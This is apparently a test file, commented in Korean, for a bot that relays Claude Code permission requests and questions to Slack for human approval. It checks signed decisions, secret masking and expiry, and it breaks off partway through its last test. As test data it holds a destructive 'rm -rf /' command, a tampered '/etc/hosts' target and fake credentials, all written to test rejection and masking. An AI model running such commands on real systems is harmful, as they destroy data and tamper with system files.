// 허용 창 · 질문 창을 슬랙으로(DESIGN.md 11장 · 「오르카 안들어와도 다 가능하도록」)
// 와 스레드 이름 「프로젝트 - 워크트리 - 키워드」.
import { test, beforeEach } from 'node:test';
import assert from 'node:assert/strict';
import { rmSync, existsSync, renameSync, unlinkSync, readFileSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { execFile } from 'node:child_process';
import { promisify } from 'node:util';
import { setOrca, calls, resetSlack, msg, PS, OWNER, CHANNEL, CONDUCTOR, WORKER, WORK_DIR, CONDUCTOR_DIR, ROOT, T, NOTIFIER, growth, GROWTH_MAX } from './helpers.mjs';
const W = await import('../bot/worker.mjs');
const { P, KEY_FILE, writeJson, readJson, ensureDirs } = await import('../bot/lib/store.mjs');
const { readKey } = await import('../bot/lib/approve.mjs');
const { signPerm, permOk, answersHash, inputHash } = await import('../bot/lib/perm.mjs');
const { makeRequest, checkDecision } = await import('../hooks/slack-permission.mjs');
const { maskSecrets } = await import('../bot/lib/text.mjs');
const { viewOf, MAX_CHUNKS } = await import('../bot/lib/permview.mjs');
const run = promisify(execFile);
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

let clock = Date.now();
globalThis.__scNow = () => clock;
// Orca 표시 이름이 있는 worktree ps(진짜 Orca 꼴: repo = 프로젝트 표시 이름, displayName = 워크트리 표시 이름)
const NAMED = () => PS().map((w) => ({ ...w, ...(w.path === WORK_DIR ? { repo: '가게앱', displayName: '오픈 준비' } : { repo: '지휘자', displayName: '지휘자' }) }));
beforeEach(() => {
  rmSync(join(process.env.SC_HOME, 'state'), { recursive: true, force: true });
  W.init();
  ensureDirs();
  resetSlack();
  globalThis.__slackUploads = [];
  globalThis.__slackFailFn = null;
  setOrca({ worktrees: NAMED() });
  clock = Date.now();
});

const ENV = { ORCA_TERMINAL_HANDLE: WORKER.handle, CLAUDE_CODE_ENTRYPOINT: 'cli' };
const hookInput = (tool, input, o = {}) => ({ hook_event_name: 'PermissionRequest', session_id: 'sess-1', tool_name: tool, tool_input: input, cwd: WORK_DIR, permission_mode: 'default', ...o });
// 훅이 쓰는 요청 파일 그대로(pid 는 이 시험 프로세스라 살아 있음)
function request(tool, input, o = {}) {
  const q = { ...makeRequest(hookInput(tool, input), ENV, clock), ...o };
  writeJson(join(P.perms(), `${q.id}.json`), q);
  return q;
}
const posts = () => calls('chat.postMessage');
const blocksText = (c) => JSON.stringify(c.args.blocks || []);
const click = (c, action, value = c.id, o = {}) => W.onInteractive({ type: 'block_actions', trigger_id: 'trig-1', user: { id: OWNER, team_id: 'T1' }, channel: { id: CHANNEL }, message: { ts: W.state().perms[c.id]?.cardTs, thread_ts: W.state().perms[c.id]?.thread }, actions: [{ action_id: action, value }], ...o });
const submit = (cb, id, values, user = OWNER) => W.onInteractive({ type: 'view_submission', user: { id: user, team_id: 'T1' }, view: { callback_id: cb, private_metadata: id, state: { values } } });
// 훅이 하는 일: 결정을 옮겨 한 번 쓰고 따져 봄
function hookTakes(q) {
  const done = join(P.permsDone(), `${q.id}.json`);
  const used = join(P.permsUsed(), `${q.id}.json`);
  renameSync(done, used);
  return checkDecision(q, readJson(used), readKey(KEY_FILE()), clock);
}

test('훅 요청 거르기: Orca 탭 · 대화 화면(cli)만, 계획 끝 · 꼴 어긋난 질문은 안 받음', () => {
  const inp = hookInput('Bash', { command: 'ls' });
  assert.ok(makeRequest(inp, ENV, clock));
  assert.equal(makeRequest(inp, { ...ENV, ORCA_TERMINAL_HANDLE: '' }, clock), null, 'Orca 탭 아님');
  assert.equal(makeRequest(inp, { ...ENV, CLAUDE_CODE_ENTRYPOINT: 'sdk-cli' }, clock), null, '-p 실행(실측)');
  assert.equal(makeRequest(inp, { ORCA_TERMINAL_HANDLE: WORKER.handle }, clock), null, '실행 꼴 모름');
  assert.equal(makeRequest({ ...inp, hook_event_name: 'PreToolUse' }, ENV, clock), null);
  assert.equal(makeRequest(hookInput('ExitPlanMode', { plan: 'x' }), ENV, clock), null, '계획 끝은 Orca 창');
  assert.equal(makeRequest(hookInput('AskUserQuestion', { questions: [{ question: '고를까요?', options: [{ label: '하나' }] }] }), ENV, clock), null, '선택지 하나뿐');
  assert.equal(makeRequest(hookInput('Bash', { command: 'x'.repeat(200001) }), ENV, clock), null, '너무 긴 입력');
  const q = makeRequest(inp, ENV, clock);
  assert.equal(q.inputHash, inputHash({ command: 'ls' }));
  assert.equal(q.expires - q.created, 29 * 60000, '설정 timeout(1800초)보다 짧게');
});

test('훅 결정 따지기: 서명 · 번호 · 세션 · 탭 · 도구 · 입력 해시 · 만료가 하나라도 어긋나면 결정 없음(= Orca 창)', () => {
  const key = readKey(KEY_FILE());
  const q = makeRequest(hookInput('Bash', { command: 'git status' }), ENV, clock);
  const d0 = { id: q.id, session: q.session, tab: q.tab, tool: q.tool, inputHash: q.inputHash, cwd: q.cwd, mode: q.mode, status: 'allow', answersHash: '', message: '', expires: q.expires, decidedAt: clock };
  const signed = (o) => { const d = { ...d0, ...o }; d.sig = signPerm(key, d); return d; };
  assert.deepEqual(checkDecision(q, signed({}), key, clock), { behavior: 'allow' });
  assert.equal(checkDecision(q, { ...signed({}), status: 'deny' }, key, clock), null, '서명 뒤 바꾼 결과');
  assert.equal(checkDecision(q, signed({}), '00'.repeat(32), clock), null, '다른 열쇠');
  for (const o of [{ id: 'aaaaaaaaaa' }, { session: 'other' }, { tab: 'term_other0001' }, { tool: 'Write' }, { inputHash: inputHash({ command: 'rm -rf /' }) }, { expires: q.expires + 1 }]) {
    assert.equal(checkDecision(q, signed(o), key, clock), null, JSON.stringify(o));
  }
  assert.equal(checkDecision(q, signed({}), key, q.expires + 1), null, '만료 뒤');
  assert.equal(checkDecision(q, signed({ answersHash: answersHash({ a: 'b' }) }), key, clock), null, '질문 창 아닌데 답 해시');
  assert.deepEqual(checkDecision(q, signed({ status: 'deny', message: '지금 말고' }), key, clock), { behavior: 'deny', message: '사용자가 슬랙에서 거절했어요. 까닭: 지금 말고' });
  assert.equal(checkDecision(q, signed({ status: 'ask' }), key, clock), null, '모르는 결과');
  // 질문 창: 답은 서명한 해시와 같고 질문마다 있어야 함
  const input = { questions: [{ question: '어느 쪽?', header: '고르기', multiSelect: false, options: [{ label: 'A' }, { label: 'B' }] }] };
  const qa = makeRequest(hookInput('AskUserQuestion', input), ENV, clock);
  const answers = { '어느 쪽?': 'B' };
  const da = { ...d0, id: qa.id, tool: qa.tool, inputHash: qa.inputHash, answersHash: answersHash(answers), answers };
  da.sig = signPerm(key, da);
  assert.deepEqual(checkDecision(qa, da, key, clock), { behavior: 'allow', updatedInput: { ...input, answers } });
  assert.equal(checkDecision(qa, { ...da, answers: { '어느 쪽?': 'A' } }, key, clock), null, '서명 뒤 바꾼 답');
  const none = { ...da, answers: {}, answersHash: '' };
  none.sig = signPerm(key, none);
  assert.equal(checkDecision(qa, none, key, clock), null, '답 없는 허용');
});

test('허용 창 카드: 맡은 스레드가 없으면 새 글(스레드 이름) → 첫 댓글에 멘션 + 입력 전문 → 허용 → 서명한 결정 → 훅이 받으면 닫힘', async () => {
  const q = request('Bash', { command: 'git push origin main', description: '올리기' });
  assert.equal(await W.processPerms(), 1);
  const root = posts().find((c) => !c.args.thread_ts);
  root.ts = W.state().perms[q.id].thread;
  assert.equal(root.args.text, '명령 실행', '뿌리는 목표 이름만(「프로젝트 - 워크트리」 · 종류 말 없이)');
  assert.deepEqual(root.args.blocks[1], { type: 'context', elements: [{ type: 'mrkdwn', text: '올리기' }] }, '요지 한 줄은 세션이 단 설명(명령 글자는 상세에만, DESIGN 13)');
  assert.doesNotMatch(JSON.stringify(root.args), /<@|sc_perm/, '뿌리에는 멘션 · 버튼 없음(스레드 첫 댓글에)');
  const card = posts().find((c) => c.args.thread_ts === root.ts);
  assert.match(card.args.blocks[0].text.text, new RegExp(`^<@${OWNER}> \\*「일하는 세션」 탭이 명령을 실행하려고 해요:\\* `), '첫 줄은 멘션 + 굵은 한 문장(종류 · 이름 칸 없이)');
  assert.equal(card.args.text, `<@${OWNER}> 명령 실행: git push origin main`, '알림 대체 글은 「이름: 한 줄」, 이름이 도구 이름이면 같은 말 두 번 없이(DESIGN 27)');
  assert.match(blocksText(card), /git push origin main/, '입력 전문');
  assert.match(blocksText(card), /\[description\]\\n올리기/);
  assert.match(blocksText(card), /\*「일하는 세션」 탭이 명령을 실행하려고 해요:\* `[^`]+`/, '첫 줄은 어느 탭이 무엇을 하려는지 + 명령 앞부분');
  assert.match(blocksText(card), /_지휘자가 물은 결정의 답이 아니에요\._\\n_이 명령 한 번을 해도 되는지만 정해요\._/, '결정 글과 헷갈리지 않게');
  assert.match(blocksText(card), /세션이 적은 설명: 올리기/, '세션 설명은 세션의 말임을 밝힘');
  assert.match(blocksText(card), /아래가 실제로 할 내용 전부예요(?:\(「[^」]+」 폴더에서\))?\./);
  assert.doesNotMatch(blocksText(card), /상황: 폴더|bypassPermissions|모드 /, '폴더 전체 경로 · 모드 이름은 안 보임');
  assert.match(blocksText(card), /까지 답이 없으면 Orca 창으로 돌아가요|Orca 에서 먼저 정하면 이 카드는 닫혀요\./);
  assert.doesNotMatch(blocksText(card), /답하는 법|자세한 내용|\*허용 창\*/);
  assert.match(blocksText(card), /sc_perm_allow/);
  assert.equal(await W.processPerms(), 0, '한 번만');
  const c = W.state().perms[q.id];
  assert.equal(c.status, 'open');
  assert.equal(W.state().threads[root.ts].owner, WORKER.handle, '그 스레드 답글은 요청한 탭으로');
  assert.equal(await click(c, 'sc_perm_allow'), 'perm-allowed');
  const d = readJson(join(P.permsDone(), `${q.id}.json`));
  assert.ok(permOk(readKey(KEY_FILE()), d), '서명된 결정');
  assert.equal(d.status, 'allow');
  assert.equal(await click(c, 'sc_perm_allow'), 'already', '두 번 누르기');
  const note = posts().filter((x) => x.args.thread_ts === root.ts).at(-1);
  assert.match(note.args.text, /^허용함\(\d\d:\d\d\) · 명령 실행: git push origin main/, '정한 뒤 답글에 무엇을 정했는지(같은 말 두 번 없이, DESIGN 27)');
  assert.deepEqual(hookTakes(q), { behavior: 'allow' });
  await W.processPerms();
  assert.equal(c.status, 'closed');
  assert.ok(!c.input && !c.view, '닫으면 입력 전문은 잊음');
  const ups = calls('chat.update');
  assert.match(JSON.stringify(ups.filter((u) => u.args.ts === c.cardTs).at(-1).args.blocks), /세션이 받았어요/);
  assert.doesNotMatch(JSON.stringify(ups.filter((u) => u.args.ts === c.cardTs).at(-1).args.blocks), /sc_perm_allow/, '닫힌 카드엔 버튼 없음');
  assert.match(ups.filter((u) => u.args.ts === root.ts).at(-1).args.blocks[0].text.text, /^\*명령 실행\*  _허용함\(\d\d:\d\d\)_$/, '뿌리에도 닫힘');
});

test('맡은 스레드가 있으면 그 스레드에 카드, 키워드는 세션이 준 --topic, 주인 아닌 사람 · 다른 카드 글 · 빈 열쇠는 안 됨', async () => {
  const root = msg({ text: '꽃집 오픈 준비 해 줘' });
  await W.onMessage(root);
  const th = W.state().threads[root.ts];
  th.owner = WORKER.handle;
  th.status = 'working';
  th.topic = '오픈 체크리스트'; // 이 스레드에서 세션이 준 키워드
  W.state().topics[WORKER.handle] = { topic: '다른 일 키워드', at: clock }; // 탭에 적힌 다른 일 키워드는 이 스레드에 안 씀
  const q = request('Write', { file_path: join(WORK_DIR, 'a.md'), content: '내용' });
  await W.processPerms();
  assert.equal(posts().filter((c) => !c.args.thread_ts).length, 0, '새 글 없음');
  const card = posts().find((c) => c.args.thread_ts === root.ts && blocksText(c).includes('sc_perm'));
  assert.match(card.args.blocks[0].text.text, /^<@UOWNER0001> \*「일하는 세션」 탭이 파일을 새로 쓰려고 해요\.\*\n/);
  assert.equal(W.state().threads[root.ts].status, 'waiting');
  const c = W.state().perms[q.id];
  assert.equal(await click(c, 'sc_perm_allow', c.id, { user: { id: 'USTRANGER', team_id: 'T1' } }), 'not-owner');
  assert.equal(await click(c, 'sc_perm_allow', c.id, { message: { ts: '1.000001' } }), 'card-mismatch');
  assert.equal(await click(c, 'sc_perm_allow', 'zzzzzzzzzz'), 'unknown');
  assert.ok(!existsSync(join(P.permsDone(), `${q.id}.json`)));
  // 요청 파일을 카드 뒤에 고치면(입력 바꿔치기) 보내지 않고 닫음
  writeJson(join(P.perms(), `${q.id}.json`), { ...readJson(join(P.perms(), `${q.id}.json`)), inputHash: inputHash({ file_path: '/etc/hosts', content: 'x' }) });
  assert.equal(await click(c, 'sc_perm_allow'), 'gone');
  assert.ok(!existsSync(join(P.permsDone(), `${q.id}.json`)));
  assert.equal(c.status, 'closed');
  assert.equal(W.state().threads[root.ts].status, 'working', '열린 카드가 없으면 일하는 중으로');
});

test('거절: 까닭 창 → 보내면 서명한 거절 + 까닭(한 줄 200자), 훅은 까닭을 세션에 전함', async () => {
  const q = request('Bash', { command: 'npm run deploy:prod' });
  await W.processPerms();
  const c = W.state().perms[q.id];
  assert.equal(await click(c, 'sc_perm_deny'), 'modal');
  const v = calls('views.open').at(-1).args;
  assert.equal(v.trigger_id, 'trig-1');
  assert.equal(v.view.callback_id, 'sc_perm_deny');
  assert.equal(v.view.private_metadata, q.id);
  assert.equal(await submit('sc_perm_deny', q.id, { why: { v: { value: '오늘은\n배포 말고' } } }, 'USTRANGER'), 'not-owner');
  assert.equal(await submit('sc_perm_deny', q.id, { why: { v: { value: '오늘은\n배포 말고' } } }), 'perm-denied');
  const d = readJson(join(P.permsDone(), `${q.id}.json`));
  assert.equal(d.message, '오늘은 배포 말고', '줄바꿈은 한 칸으로');
  assert.deepEqual(hookTakes(q), { behavior: 'deny', message: '사용자가 슬랙에서 거절했어요. 까닭: 오늘은 배포 말고' });
  await W.processPerms();
  assert.equal(c.status, 'closed');
  assert.match(posts().at(-1).args.text, /^거절함\(\d\d:\d\d\)/);
});

test('질문 창: 질문 하나면 선택지 버튼 → 고른 답이 updatedInput.answers 로, 여럿 · 여럿 고르기는 답 고르기 창, 직접 쓰기 창', async () => {
  const one = { questions: [{ question: '어느 결제사로 할까요?', header: '결제', multiSelect: false, options: [{ label: '토스', description: '수수료 낮음' }, { label: '나이스' }] }] };
  const q = request('AskUserQuestion', one);
  await W.processPerms();
  const card = posts().find((c) => c.args.thread_ts);
  assert.match(card.args.blocks[0].text.text, /\*「일하는 세션」 세션이 고르기 질문을 했어요\.\*\n고른 답이 그 세션에 바로 가요\./);
  assert.match(blocksText(card), /어느 결제사로 할까요\?/);
  assert.match(blocksText(card), /sc_perm_pick_1/);
  const c = W.state().perms[q.id];
  assert.equal(await click(c, 'sc_perm_pick_1', `${q.id}:0`), 'bad-value', '버튼 번호와 값이 다름');
  assert.equal(await click(c, 'sc_perm_pick_1', `${q.id}:1`), 'perm-allowed');
  assert.deepEqual(hookTakes(q), { behavior: 'allow', updatedInput: { ...one, answers: { '어느 결제사로 할까요?': '나이스' } } });
  // 질문 둘 + 여럿 고르기
  const two = { questions: [
    { question: '무엇을 넣을까요?', header: '기능', multiSelect: true, options: [{ label: '쿠폰' }, { label: '포인트' }, { label: '리뷰' }] },
    { question: '언제 올릴까요?', header: '때', multiSelect: false, options: [{ label: '오늘' }, { label: '내일' }] },
  ] };
  const q2 = request('AskUserQuestion', two);
  await W.processPerms();
  const c2 = W.state().perms[q2.id];
  assert.equal(await click(c2, 'sc_perm_answer'), 'modal');
  const view = calls('views.open').at(-1).args.view;
  assert.equal(view.blocks.filter((b) => b.type === 'input').length, 2);
  assert.equal(view.blocks[1].element.type, 'checkboxes');
  assert.equal(await submit('sc_perm_answer', q2.id, { q0: { v: { selected_options: [] } }, q1: { v: { selected_option: { value: '0' } } } }), 'bad', '덜 고름');
  assert.equal(c2.status, 'open');
  assert.equal(await submit('sc_perm_answer', q2.id, { q0: { v: { selected_options: [{ value: '0' }, { value: '2' }] } }, q1: { v: { selected_option: { value: '1' } } } }), 'perm-allowed');
  assert.deepEqual(hookTakes(q2).updatedInput.answers, { '무엇을 넣을까요?': '쿠폰, 리뷰', '언제 올릴까요?': '내일' });
  // 직접 쓰기
  const q3 = request('AskUserQuestion', one);
  await W.processPerms();
  const c3 = W.state().perms[q3.id];
  assert.equal(await click(c3, 'sc_perm_write'), 'modal');
  assert.equal(await submit('sc_perm_write', q3.id, { q0: { v: { value: '둘 다 견적 받아 봐' } } }), 'perm-allowed');
  assert.deepEqual(hookTakes(q3).updatedInput.answers, { '어느 결제사로 할까요?': '둘 다 견적 받아 봐' });
  // 답 안 함 → 거절(세션은 질문을 넘김)
  const q4 = request('AskUserQuestion', one);
  await W.processPerms();
  await click(W.state().perms[q4.id], 'sc_perm_deny');
  assert.equal(await submit('sc_perm_deny', q4.id, {}), 'perm-denied');
  assert.deepEqual(hookTakes(q4), { behavior: 'deny', message: '사용자가 슬랙에서 이 질문에 답하지 않고 넘겼어요.' });
});

test('Orca 에서 먼저 정함(훅이 사라짐) · 시간 지남 · 훅이 결정을 못 씀: 카드를 닫고 이유를 적음', async () => {
  const q = request('Bash', { command: 'ls' });
  await W.processPerms();
  const c = W.state().perms[q.id];
  unlinkSync(join(P.perms(), `${q.id}.json`)); // 훅이 끝나며 요청을 지움(Orca 에서 먼저 정하면 훅이 취소됨)
  await W.processPerms();
  assert.equal(c.status, 'closed');
  assert.match(JSON.stringify(calls('chat.update').filter((u) => u.args.ts === c.cardTs).at(-1).args.blocks), /Orca 에서 먼저 정해졌거나/);
  assert.equal(await click(c, 'sc_perm_allow'), 'already');
  // 죽은 pid(훅이 강제로 죽음)
  const dead = (await run(process.execPath, ['-e', 'console.log(process.pid)'])).stdout.trim();
  const q2 = request('Bash', { command: 'ls -la' }, { pid: Number(dead) });
  await W.processPerms();
  assert.equal(W.state().perms[q2.id].status, 'closed', '올리기 전에 끝난 요청은 카드 없이');
  assert.ok(!posts().some((p) => JSON.stringify(p.args).includes('ls -la')));
  // 시간 지남
  const q3 = request('Bash', { command: 'pwd' });
  await W.processPerms();
  clock = q3.expires - 19000; // 훅이 끝내기 20초 전에 카드를 닫음
  await W.processPerms();
  const c3 = W.state().perms[q3.id];
  assert.equal(c3.status, 'closed');
  assert.match(JSON.stringify(calls('chat.update').filter((u) => u.args.ts === c3.cardTs).at(-1).args.blocks), /정하지 않아 닫았어요/);
  // 훅이 서명 확인에 실패해 .bad 로 옮김
  clock = Date.now();
  const q4 = request('Bash', { command: 'whoami' });
  await W.processPerms();
  const c4 = W.state().perms[q4.id];
  await click(c4, 'sc_perm_allow');
  renameSync(join(P.permsDone(), `${q4.id}.json`), join(P.permsUsed(), `${q4.id}.bad`));
  await W.processPerms();
  assert.equal(c4.status, 'closed');
  assert.match(c4.closed, /받지 못해 Orca 창으로/);
});

test('꼴이 어긋난 요청(입력 해시 · 탭 · 계획 끝)은 카드 없이, 비밀값이 걸리면 카드에 내용 · 허용 없음, 아주 긴 입력은 파일로 전문 · 못 올리면 허용 버튼 없음', async () => {
  const q = request('Bash', { command: 'ls' }, { inputHash: inputHash({ command: 'other' }) });
  const q2 = request('Bash', { command: 'ls' }, { tab: 'nottab' });
  const q3 = request('Bash', { command: 'ls' }, { tool: 'ExitPlanMode' });
  await W.processPerms();
  for (const x of [q, q2, q3]) assert.equal(W.state().perms[x.id].status, 'closed', x.id);
  assert.equal(posts().length, 0);
  // 비밀값 가림
  const pw = ['pass', 'word'].join('');
  const qs = request('Bash', { command: `mysql -u root --${pw}=Hunter2secretValue -e "select 1"` });
  await W.processPerms();
  const cs = W.state().perms[qs.id];
  const card = posts().filter((c) => c.args.thread_ts === cs.thread && blocksText(c).includes('sc_perm_deny')).at(-1);
  assert.doesNotMatch(blocksText(card), /Hunter2secretValue/);
  assert.ok(!posts().some((c) => JSON.stringify(c.args).includes('Hunter2secretValue')), '어느 글에도 비밀값 없음');
  assert.match(blocksText(card), /싣지 않았어요/, '비밀값이 걸리면 내용을 아예 싣지 않음(보안검토 r2)');
  assert.ok(!blocksText(card).includes('sc_perm_allow'), '내용을 못 보이니 허용 단추도 없음');
  assert.ok(!blocksText(card).includes('mysql'), '명령 앞부분도 싣지 않음');
  // 아주 긴 입력
  const big = { content: 'ㄱ'.repeat(2800 * (MAX_CHUNKS + 2)), file_path: join(WORK_DIR, 'big.md') };
  assert.equal(viewOf(big).full, false);
  const qb = request('Write', big);
  await W.processPerms();
  const cb = W.state().perms[qb.id];
  assert.equal(cb.fileOk, true, '전문 파일을 스레드에 올림');
  assert.equal(calls('files.completeUploadExternal').length, 1);
  assert.match(blocksText(posts().find((c) => c.args.ts === cb.cardTs || (c.args.thread_ts === cb.thread && blocksText(c).includes('sc_perm_allow')))), /sc_perm_allow/);
  globalThis.__slackFailFn = (m) => (m === 'files.getUploadURLExternal' ? 'not_allowed_token_type' : '');
  const qb2 = request('Write', big);
  await W.processPerms();
  const cb2 = W.state().perms[qb2.id];
  assert.equal(cb2.fileOk, false);
  const card2 = posts().filter((c) => c.args.thread_ts === cb2.thread).at(-1);
  assert.doesNotMatch(blocksText(card2), /sc_perm_allow/, '전문을 다 못 보이면 허용 버튼 없음');
  assert.match(blocksText(card2), /전문 파일을 못 올렸어요/);
  assert.equal(await click(cb2, 'sc_perm_allow'), 'no-allow');
  assert.ok(!existsSync(join(P.permsDone(), `${qb2.id}.json`)));
});

test('정한 뒤 답글 끝에 아직 남은 승인 · 허용(스레드 링크), 승인 카드도 같은 꼴', async () => {
  const a = request('Bash', { command: 'echo a' });
  const b = request('Bash', { command: 'echo b' });
  await W.processPerms();
  await click(W.state().perms[a.id], 'sc_perm_allow');
  const note = posts().at(-1).args.text;
  assert.match(note, /아직 답하지 않은 승인 · 허용이 1개 있어요/);
  assert.match(note, /• 명령 실행: echo b \(<https:\/\/example\.slack\.com\/archives\/[^|]+\|스레드>\)/);
  await click(W.state().perms[b.id], 'sc_perm_allow');
  assert.doesNotMatch(posts().at(-1).args.text, /아직 남은/, '남은 것이 없으면 줄 없음');
});

// sc 를 실제로 돌리며 봇이 도는 것처럼
async function sc(args, tab = WORKER.handle, cwd = WORK_DIR) {
  let done = false;
  const p = run(process.execPath, [join(ROOT, 'bin', 'sc.mjs'), ...args], { cwd, env: { ...process.env, ORCA_TERMINAL_HANDLE: tab, SC_WAIT_MS: '8000' } }).then(
    (r) => ({ code: 0, out: r.stdout, err: r.stderr }),
    (x) => ({ code: x.code, out: x.stdout, err: x.stderr }),
  );
  p.finally(() => { done = true; });
  while (!done) {
    await W.processOutbox();
    await W.processRequests();
    await sleep(40);
  }
  return p;
}

test('스레드 이름: 목표 이름(--topic, 없으면 첫 줄)만, 「프로젝트 - 워크트리」 없이, 결과 · 질문 · 승인 댓글 머리 줄도 같은 이름', async () => {
  const r = await sc(['notify', '결정', '--from', '가게앱 - 오픈 준비', '--topic', '결제사 고르기', '--text', '**토스로 할지 나이스로 할지**\n- 추천: 토스', '--user-share'], NOTIFIER.handle);
  assert.equal(r.code, 0, r.err);
  const root = posts().find((c) => !c.args.thread_ts);
  const rootTs = () => Object.values(W.state().threads).filter((t) => t.notice).sort((a, b) => b.ts.localeCompare(a.ts))[0].ts;
  root.ts = rootTs();
  assert.equal(root.args.text, '결제사 고르기');
  assert.deepEqual(root.args.blocks[1], { type: 'context', elements: [{ type: 'mrkdwn', text: '토스로 할지 나이스로 할지' }] }, '키워드를 따로 주면 요지 한 줄을 작게');
  const d = posts().find((c) => c.args.thread_ts === root.ts);
  assert.match(d.args.blocks[0].text.text, new RegExp(`^<@${OWNER}> \\*토스로 할지 나이스로 할지\\*$`), '댓글 머리는 굵은 한 줄(이름은 뿌리 글에)');
  // 키워드가 없으면 첫 줄이 키워드, 머리 줄엔 자리만(같은 말 두 번 안 씀)
  await sc(['notify', '할 일', '--from', '오픈 준비', '--text', '슬랙 앱 권한 누르기'], NOTIFIER.handle);
  const root2 = posts().filter((c) => !c.args.thread_ts).at(-1);
  root2.ts = rootTs();
  assert.equal(root2.args.text, '슬랙 앱 권한 누르기');
  const d2 = posts().find((c) => c.args.thread_ts === root2.ts);
  assert.match(d2.args.blocks[0].text.text, new RegExp(`^<@${OWNER}> \\*슬랙 앱 권한 누르기\\*$`), '키워드가 첫 줄이면 한 번만');
  // 사용자가 연 일 스레드: 맡은 탭이 --topic 을 주면 그 뒤 결과 · 질문 · 승인 머리 줄에
  const m = msg({ text: '꽃집 결제 붙여 줘' });
  await W.onMessage(m);
  await W.deliverOnce();
  const t = await sc(['take', m.ts, '--topic', '토스 결제 연동']);
  assert.equal(t.code, 0, t.err);
  assert.equal(W.state().topics[WORKER.handle].topic, '토스 결제 연동');
  await sc(['say', m.ts, '--question', '테스트 키로 먼저 붙일까요?', '--user-share'], CONDUCTOR.handle);
  const qn = posts().filter((c) => c.args.thread_ts === m.ts).at(-1);
  assert.match(qn.args.blocks[0].text.text, new RegExp(`^<@${OWNER}> \\*테스트 키로 먼저 붙일까요\\?\\*$`));
  assert.match(qn.args.text, /^<@\w+> 토스 결제 연동: /, '목표 이름은 알림 미리 보기에');
  const a = await sc(['ask', m.ts, '--what', 'main 에 올리기', '--cmd', 'git push origin main']);
  assert.equal(a.code, 0, a.err);
  const card = posts().filter((c) => c.args.thread_ts === m.ts).at(-1);
  assert.match(card.args.blocks[0].text.text, new RegExp(`^<@${OWNER}> \\*main 에 올리기\\*$`), '첫 줄은 무엇을 승인해 달라는지(--what) 굵은 한 문장');
  assert.match(JSON.stringify(card.args.blocks), /승인하면 만든 것을 코드 저장소\(GitHub 등\)에 올려요\./, '봇이 명령을 보고 쓴 쉬운 말은 설명 끝 해요체 문장으로');
  assert.match(JSON.stringify(card.args.blocks.at(-2)), /까지 답이 없으면 이 요청은 닫혀요\./, '마감 시각만 버튼 위 작은 글 한 줄');
  assert.doesNotMatch(JSON.stringify(card.args.blocks), /왜 하나요|되돌릴 수 있나요|답하는 법|승인 요청/);
  assert.doesNotMatch(JSON.stringify(card.args.blocks), /git push/, '명령 글자는 카드에 안 보임');
  assert.match(JSON.stringify(card.args.blocks), /"요청한 곳: 일하는 세션"/, '어느 세션이 물었는지는 작게');
  assert.doesNotMatch(JSON.stringify(card.args.blocks), /요청함/, '개조식 「요청함」 없음');
  // 키워드 꼴
  for (const bad of ['가'.repeat(31), '두 줄\n키워드', ['xox', 'b-1234567890-abcdefghij'].join('')]) {
    const x = await sc(['say', m.ts, '--progress', '진행', '--topic', bad]);
    assert.notEqual(x.code, 0, bad);
  }
});

test('결과 글 양식 알림(지휘모드 결과 보고 꼴): 빠진 칸을 sc 가 알려 주되 막지 않음', async () => {
  const m = msg({ text: '일 하나' });
  await W.onMessage(m);
  await W.deliverOnce();
  const f = join(T, 'res-gap.md');
  writeFileSync(f, '키트를 고쳤어요.\n\n자세한 건 PR 에.');
  const r = await sc(['say', m.ts, '--result', f], CONDUCTOR.handle, CONDUCTOR_DIR);
  assert.equal(r.code, 0, r.err);
  assert.match(r.err, /알림: 결과 글에 확인한 것이 안 보여요/);
  assert.match(r.err, /직접 하실 일이 안 보여요/);
  assert.match(r.err, /남은 걱정이 안 보여요/);
  writeFileSync(f, '**키트를 고쳤어요.**\n\n확인한 것: 시험 102개 통과\n\n사용자 할 일: 없음\n\n남은 위험: 없음');
  const r2 = await sc(['say', m.ts, '--result', f], CONDUCTOR.handle, CONDUCTOR_DIR);
  assert.doesNotMatch(r2.err, /알림: 결과 글에/);
});

test('비밀값 · 개인정보 가림(maskSecrets): 값만 가리고 시험 주소는 둠', () => {
  const pw = ['pass', 'word'].join('');
  const s = [`${pw}=hunter2abcdef`, 'Authorization: Bearer abcdefghijklmnop123456', ['user', 'company.co.kr'].join('@'), ['dev', 'example.com'].join('@'), '010-1234-5678', `-----BEGIN ${'PRIVATE'} KEY-----\nMIIabc\n-----END ${'PRIVATE'} KEY-----`].join('\n');
  const m = maskSecrets(s);
  assert.doesNotMatch(m.text, /hunter2abcdef|abcdefghijklmnop123456|company\.co\.kr|1234-5678|MIIabc/);
  assert.match(m.text, new RegExp(`${pw}=«가림`));
  assert.match(m.text, /example\.com/, '시험 주소는 둠');
  assert.ok(m.n >= 5);
});

// 진짜 훅 프로세스를 돌려 봄(Claude Code 가 하듯 표준 입력으로 주고 표준 출력을 읽음)
import { spawn } from 'node:child_process';
const { writeText } = await import('../bot/lib/store.mjs');
function hookRun(inp, env = {}) {
  const ch = spawn(process.execPath, [join(ROOT, 'hooks', 'slack-permission.mjs')], { env: { ...process.env, ...ENV, SC_PERM_WAIT_MS: '60000', SC_PERM_POLL_MS: '30', ...env }, stdio: ['pipe', 'pipe', 'pipe'] });
  let out = '';
  ch.stdout.on('data', (b) => { out += b; });
  const done = new Promise((r) => ch.on('exit', (code) => r({ code, out })));
  ch.stdin.end(JSON.stringify(inp));
  return { ch, done };
}
// 상한은 실패할 때만 닿음: 훅 · 봇이 느린 PC 에서도 흔들리지 않게 넉넉히(전에는 8초)
async function until(f, ms = 60000) {
  const end = Date.now() + ms;
  while (Date.now() < end) {
    clock = Date.now();
    await W.processPerms();
    const v = f();
    if (v) return v;
    await sleep(30);
  }
  throw new Error('시간 안에 안 됨');
}

test('진짜 훅: 봇이 살아 있으면 요청 → 슬랙에서 허용 → 훅이 allow 를 찍고 끝, 결정은 한 번 쓰고 옮김', async () => {
  writeText(P.beat(), `${Date.now()}\n`);
  const h = hookRun(hookInput('Bash', { command: 'git push origin feature' }));
  const c = await until(() => Object.values(W.state().perms).find((x) => x.status === 'open'));
  assert.equal(await click(c, 'sc_perm_allow'), 'perm-allowed');
  const r = await h.done;
  assert.equal(r.code, 0);
  assert.deepEqual(JSON.parse(r.out), { hookSpecificOutput: { hookEventName: 'PermissionRequest', decision: { behavior: 'allow' } } });
  assert.ok(existsSync(join(P.permsUsed(), `${c.id}.json`)) && !existsSync(join(P.permsDone(), `${c.id}.json`)), '결정은 옮겨 한 번만');
